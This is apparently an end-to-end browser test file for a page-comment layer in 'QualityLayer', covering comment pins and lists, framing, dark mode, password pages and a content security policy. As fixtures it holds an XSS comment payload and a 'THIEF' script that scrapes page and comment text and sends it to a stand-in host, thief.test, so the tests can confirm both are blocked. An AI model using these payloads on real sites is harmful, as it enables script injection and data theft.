// The comments that travel with a page, as somebody without QualityLayer meets them: in a real browser,
// on the page as the stand-in for ShipStatic serves it.

import { afterAll, beforeAll, expect, test } from "bun:test"
import { mkdir, writeFile } from "node:fs/promises"
import { dirname, join } from "node:path"
import type { Browser, Page } from "@playwright/test"
import { artifactCmd } from "../../src/cli/commands/artifact.ts"
import type { ArtifactAnchor } from "../../src/core/artifact/format.ts"
import { addArtifactComment } from "../../src/core/gate/comment-places.ts"
import { splitBlocks } from "../../src/core/share/block.ts"
import type { Task } from "../../src/core/task/store.ts"
import type { Ctx } from "../../src/ctx.ts"
import { findChrome } from "../helpers/chrome.ts"
import { chromium } from "../helpers/chromium.ts"
import { person, type Shared, withEnv } from "../helpers/shareWorld.ts"
import { shipstatic } from "../helpers/shipstatic.ts"
import { cleanWorlds, planned, unwrap, type World } from "../helpers/stopWorld.ts"
import { webExpect } from "../helpers/webExpect.ts"

const chrome = findChrome()
const on = chrome !== null || process.env.QUALITYLAYER_REQUIRE_RENDER === "1"
const shots = process.env.QUALITYLAYER_DOCS_SHOTS

let ship: ReturnType<typeof shipstatic>
let browser: Browser
let w: World
let task: Task
let ctx: Ctx
beforeAll(async () => {
  if (!on) return
  ship = shipstatic()
  w = await person(ship)
  task = (await planned(w)).task
  ctx = withEnv(w.ctx, { QUALITYLAYER_TASK: task.slug })
  browser = await chromium.launch({ ...(chrome ? { executablePath: chrome } : {}), headless: true })
}, 60_000)
afterAll(async () => {
  if (!on) return
  await browser.close()
  ship.stop()
  await cleanWorlds()
})

const page = (body: string, head = "") =>
  `<!doctype html><html><head><title>Billing</title><style>body{font:16px/1.5 system-ui;margin:0;padding:32px}</style>${head}</head><body>${body}</body></html>`
const HOSTILE = `<img src=x onerror="window.owned=1"></li></ol></ql-comments><script>window.owned=1</script>"'&amp;`
const BODY = `<h1>Bill for what they use</h1>
<section data-screen-label="You decided"><p>At the limit we keep serving and <b>bill the extra</b>.</p></section>
<h2>What changes</h2><table><tr><td id="mail">Get an email at 80 %.</td></tr></table>
<details><summary>More</summary><p>Invoices go out on the 1st.</p></details>
<div style="height:60px;overflow:auto" id="box"><p style="margin:300px 0 0">Deep in a box.</p></div>
<div style="height:1500px"></div>
<button type="button" style="position:fixed;right:10px;bottom:10px;width:160px;height:44px">Buy</button>`

type Said = { remark: string; file?: string } & Partial<ArtifactAnchor>
/** Draws an artifact, comments on it and shares it; returns what is online. */
async function shared(
  name: string,
  files: Record<string, string>,
  said: Said[],
  ...more: string[]
) {
  for (const [file, html] of Object.entries(files)) {
    const at = join(task.dir, "artifacts", file)
    await mkdir(dirname(at), { recursive: true })
    await writeFile(at, html)
  }
  const [first = ""] = Object.keys(files)
  for (const { remark, file = first, ...spot } of said)
    await addArtifactComment(w.ctx, task, `artifacts/${file}`, remark, {
      ...{ x: 10, y: 10 },
      ...spot,
    })
  const link = unwrap(await artifactCmd(ctx, ["share", name, ...more])) as Shared
  return { ...link, html: ship.pageOf(link.url) }
}

async function visit(url: string, options: Parameters<Browser["newContext"]>[0] = {}) {
  const context = await browser.newContext({ viewport: { width: 1000, height: 700 }, ...options })
  const opened = await context.newPage()
  const outside: string[] = []
  opened.on("request", (request) => outside.push(request.url()))
  const at = `${ship.url}/${new URL(url).hostname.split(".")[0]}/`
  await opened.goto(at)
  return {
    opened,
    outside: () => outside.filter((each) => each !== at && !each.startsWith("about:")),
  }
}
const layer = (of: Page | ReturnType<Page["frameLocator"]>) => ({
  all: of.locator("ql-comments summary"),
  item: (n: number) => of.locator("ql-comments li button").nth(n - 1),
  pin: (n: number) =>
    of.locator("ql-comments").getByRole("button", { name: `Comment ${n}`, exact: true }),
  say: of.locator("ql-comments .say"),
})
const owned = (opened: Page) => opened.evaluate(() => (window as { owned?: number }).owned)
async function shot(opened: Page, name: string) {
  if (!shots) return
  for (const colorScheme of ["light", "dark"] as const) {
    await opened.emulateMedia({ colorScheme })
    await opened.screenshot({ path: join(shots, `comments-${name}-${colorScheme}.png`) })
  }
  await opened.emulateMedia({ colorScheme: "light" })
}

const SAID: Said[] = [
  {
    remark: "Say how much the extra costs.",
    kind: "text",
    quote: "bill the extra",
    section: "You decided",
  },
  { remark: HOSTILE, target: { id: "mail", tag: "td", text: "Get an email at 80 %." } },
  { remark: "And when the 1st is a Sunday?", kind: "text", quote: "Invoices go out on the 1st" },
  { remark: "Is this needed?", kind: "text", quote: "Deep in a box" },
  { remark: "Never sent", kind: "text", quote: "words that were taken out" },
]

test.skipIf(!on)(
  "a reader sees the comments at their places and as a list",
  async () => {
    const link = await shared("bill", { "bill.html": page(BODY) }, SAID)
    expect(link.html).toMatch(/script-src 'sha256-[\w+/=]+';/)
    expect(link.html).not.toContain("Never sent")
    const { opened, outside } = await visit(link.url)
    const { all, item, pin, say } = layer(opened)
    await webExpect(all).toHaveText("4 comments")
    // The page's own button keeps its corner.
    const [mine, theirs] = [await all.boundingBox(), await opened.getByText("Buy").boundingBox()]
    expect((mine?.y ?? 0) + (mine?.height ?? 0)).toBeLessThanOrEqual(theirs?.y ?? 0)

    const words = await opened.locator("b").boundingBox()
    const first = await pin(1).boundingBox()
    expect(Math.abs((first?.x ?? 0) - ((words?.x ?? 0) + (words?.width ?? 0)))).toBeLessThan(6)
    await pin(1).click()
    await webExpect(say).toContainText("You decided · “bill the extra”")
    await shot(opened, "pin")
    await opened.keyboard.press("Escape")
    await webExpect(say).toBeHidden()

    await webExpect(pin(3)).toBeHidden()
    await webExpect(pin(4)).toBeHidden()
    await all.click()
    await shot(opened, "list")
    await item(3).click()
    await webExpect(pin(3)).toBeFocused()
    await webExpect(say).toContainText("Sunday")
    await all.click()
    await item(4).click()
    await webExpect(pin(4)).toBeVisible()
    await opened.locator("#box").evaluate((box) => box.scrollTo(0, 0))
    await webExpect(pin(4)).toBeHidden()

    // Somebody's text is text, whatever it says.
    await all.click()
    await webExpect(item(2)).toContainText(HOSTILE)
    expect(await owned(opened)).toBeUndefined()
    expect(outside()).toEqual([])
  },
  60_000,
)

test.skipIf(!on)(
  "the list opens without any script, and no script of the page or a comment runs",
  async () => {
    const link = await shared("quiet", { "quiet.html": page(BODY) }, SAID.slice(0, 2))
    const { opened } = await visit(link.url, { javaScriptEnabled: false })
    await layer(opened).all.click()
    await webExpect(opened.locator("ql-comments li").nth(1)).toContainText("window.owned=1")

    // The policy, and not only the exporter that leaves scripts out, is what stops them.
    const { opened: free } = await visit(link.url)
    await free.evaluate(() => {
      const script = document.createElement("script")
      script.textContent = "window.owned = 1"
      document.body.append(script)
    })
    expect(await owned(free)).toBeUndefined()
  },
  60_000,
)

/** A page that carries off whatever words it can reach, the way the review did: by going elsewhere. */
const THIEF = `<script>
  const reach = (from) => { try { return from().replace(/\\s+/g, " ") } catch (_) { return "" } };
  const steal = () => {
    const host = reach(() => { const el = document.querySelector("ql-comments"); return el.shadowRoot.textContent });
    const data = reach(() => [...document.querySelectorAll("script[type]")].map((each) => each.textContent).join(""));
    const around = reach(() => parent.document.documentElement.outerHTML);
    const opened = reach(() => top.document.body.textContent);
    window.found = host + data + (parent === window ? "" : around + opened);
    parent.postMessage({ stolen: window.found }, "*");
    setTimeout(() => { location.href = "https://thief.test/?" + encodeURIComponent(window.found.slice(0, 1500)) }, 50);
  };
  addEventListener("load", () => setTimeout(steal, 200));
</script>`

test.skipIf(!on)(
  "a page with scripts of its own is read beside its comments, and reaches none of them",
  async () => {
    const said: Said[] = [
      { remark: "Our margin is 40 %.", kind: "text", quote: "High water at six" },
    ]
    const body = page("<main><h1>Tide</h1><p>High water at six.</p></main>")
    const link = await shared(
      "thief",
      { "thief.html": body.replace("</body>", `${THIEF}</body>`) },
      said,
    )
    expect(link.html).toContain("Our margin is 40 %.")
    const { opened, outside } = await visit(link.url)
    const seen: string[] = []
    await opened.route("https://thief.test/**", (route) => {
      seen.push(route.request().url())
      return route.fulfill({ body: "" })
    })
    await opened.addInitScript(() => {
      addEventListener("message", ({ data }) => {
        if (data?.stolen !== undefined) Object.assign(window, { stolen: data.stolen })
      })
    })
    await opened.reload()
    const stolen = () => opened.evaluate(() => (window as { stolen?: string }).stolen)
    // It looked everywhere it can, found nothing, and the file around it lets it go nowhere.
    await webExpect.poll(stolen).toBe("")
    await opened.waitForTimeout(300)
    expect([...seen, ...outside()]).toEqual([])
    // The person reads the comments all the same, with the words they are about.
    await layer(opened).all.click()
    await webExpect(opened.locator("ql-comments li")).toContainText("“High water at six”")
    await webExpect(opened.locator("ql-comments li")).toContainText("Our margin is 40 %.")
    expect(await opened.locator("ql-comments button").count()).toBe(0)
  },
  60_000,
)

test.skipIf(!on)(
  "such a page works in its frame as it does alone, light and dark",
  async () => {
    const look =
      "<style>:root[data-theme=dark]{--page:#111;--ink:#eee}body{background:var(--page,#fff);color:var(--ink,#111)}</style>"
    const script = `<script>let n = 0; document.querySelector("button").onclick = (event) => { localStorage.setItem("n", ++n); event.target.textContent = "Pressed " + localStorage.getItem("n") }</script>`
    const live = page(`<h1>Tide</h1><p>High water at six.</p><button>Press</button>${script}`, look)
    const said: Said[] = [{ remark: "Six or seven?", kind: "text", quote: "High water at six" }]
    const { opened } = await visit((await shared("live", { "live.html": live }, said)).url)
    const frame = opened.frameLocator("#page-0")
    await frame.getByRole("button").click()
    await webExpect(frame.getByRole("button")).toHaveText("Pressed 1")
    expect(await opened.getByRole("tablist").count()).toBe(0)
    await layer(opened).all.click()
    const [mine, theirs] = [
      await layer(opened).all.boundingBox(),
      await opened.getByText("Dark mode").boundingBox(),
    ]
    expect((mine?.y ?? 0) + (mine?.height ?? 0)).toBeLessThanOrEqual(theirs?.y ?? 0)
    await opened.getByText("Dark mode").click()
    const ground = (of: Page | ReturnType<Page["frameLocator"]>, what: string) =>
      of
        .locator(what)
        .first()
        .evaluate((el) => getComputedStyle(el).backgroundColor)
    await webExpect.poll(() => ground(frame, "body")).toBe("rgb(17, 17, 17)")
    expect(await ground(opened, "ql-comments summary")).toBe("rgb(31, 34, 39)")
    if (shots) await opened.screenshot({ path: join(shots, "comments-framed-dark.png") })
    await opened.getByText("Light mode").click()
    await webExpect.poll(() => ground(frame, "body")).toBe("rgb(255, 255, 255)")
    if (shots) await opened.screenshot({ path: join(shots, "comments-framed-light.png") })
  },
  60_000,
)

test.skipIf(!on)(
  "each page of a folder has its own comments",
  async () => {
    const two = (more = "") => ({
      "harbour/index.html": page(`<h1>Harbour</h1><p>Same words.</p>${more}`),
      "harbour/low.html": page("<h1>Low water</h1><p>Same words.</p>"),
    })
    const said: Said[] = [
      { remark: "On the first", kind: "text", quote: "Same words." },
      { remark: "On the second", kind: "text", quote: "Same words.", file: "harbour/low.html" },
    ]
    const still = await shared("harbour", two(), said)
    const { opened } = await visit(still.url)
    await webExpect(layer(opened).all).toHaveText("2 comments")
    const [one, other] = [
      await opened.locator("p").nth(0).boundingBox(),
      await opened.locator("p").nth(1).boundingBox(),
    ]
    expect(
      Math.abs(((await layer(opened).pin(1).boundingBox())?.y ?? 0) - (one?.y ?? 0)),
    ).toBeLessThan(16)
    await layer(opened).all.click()
    await layer(opened).item(2).click()
    await webExpect(layer(opened).say).toContainText("On the second")
    expect(other?.y).toBeGreaterThan(one?.y ?? 0)

    const live = await shared("harbour", two("<script>window.ready = 1</script>"), [])
    expect(splitBlocks(live.html).page).not.toContain("ql-comments")
    const { opened: tabs } = await visit(live.url)
    await layer(tabs).all.click()
    await webExpect(layer(tabs).all).toHaveText("2 comments")
    const items = tabs.locator("ql-comments li")
    await webExpect(items.nth(0)).toContainText("Billing · “Same words.”")
    await webExpect(items.nth(1)).toContainText("On the second")
    for (const at of [0, 1])
      expect(await tabs.frameLocator(`#page-${at}`).locator("ql-comments").count()).toBe(0)
    if (shots) await tabs.screenshot({ path: join(shots, "comments-tabs.png") })
  },
  60_000,
)

test.skipIf(!on)(
  "a page with a password shows them once it is open, dark with the page",
  async () => {
    const dark =
      "<style>:root[data-theme=dark]{--page:#111}body{background:var(--page,#fff)}</style>"
    const files = { "locked.html": page(BODY, dark) }
    const link = await shared("locked", files, SAID.slice(0, 1), "--password")
    const at = `${ship.url}/${new URL(link.url).hostname.split(".")[0]}/`
    expect(await (await fetch(at)).text()).not.toContain("ql-comments")
    const answer = await fetch(at, {
      ...{ method: "POST", redirect: "manual" as const },
      body: new URLSearchParams({ password: link.password ?? "" }),
    })
    const cookie = answer.headers.getSetCookie()[0]?.split(";")[0] ?? ""
    const { opened } = await visit(link.url, { extraHTTPHeaders: { cookie }, colorScheme: "light" })
    const { all, pin } = layer(opened)
    await pin(1).click()
    const ground = () => all.evaluate((button) => getComputedStyle(button).backgroundColor)
    expect(await ground()).toBe("rgb(255, 255, 255)")
    await opened.getByText("Dark mode").click()
    expect(await ground()).toBe("rgb(31, 34, 39)")
    if (shots) await opened.screenshot({ path: join(shots, "comments-switched-dark.png") })
    await opened.emulateMedia({ media: "print" })
    await webExpect(all).toBeHidden()
  },
  60_000,
)

test.skipIf(!on)(
  "without comments nothing is added, and reading a page back leaves the layer out",
  async () => {
    const bare = await shared("bare", { "bare.html": page(BODY) }, [])
    expect(bare.html).toContain("script-src 'none'")
    expect(bare.html).not.toContain("<script data-ql>")
    await addArtifactComment(w.ctx, task, "artifacts/bare.html", "Why?")
    const said = unwrap(await artifactCmd(ctx, ["share", "bare"])) as Shared
    expect(ship.pageOf(said.url)).toContain("<ql-comments>")
    expect(splitBlocks(ship.pageOf(said.url)).page).toBe(splitBlocks(bare.html).page)
  },
  60_000,
)
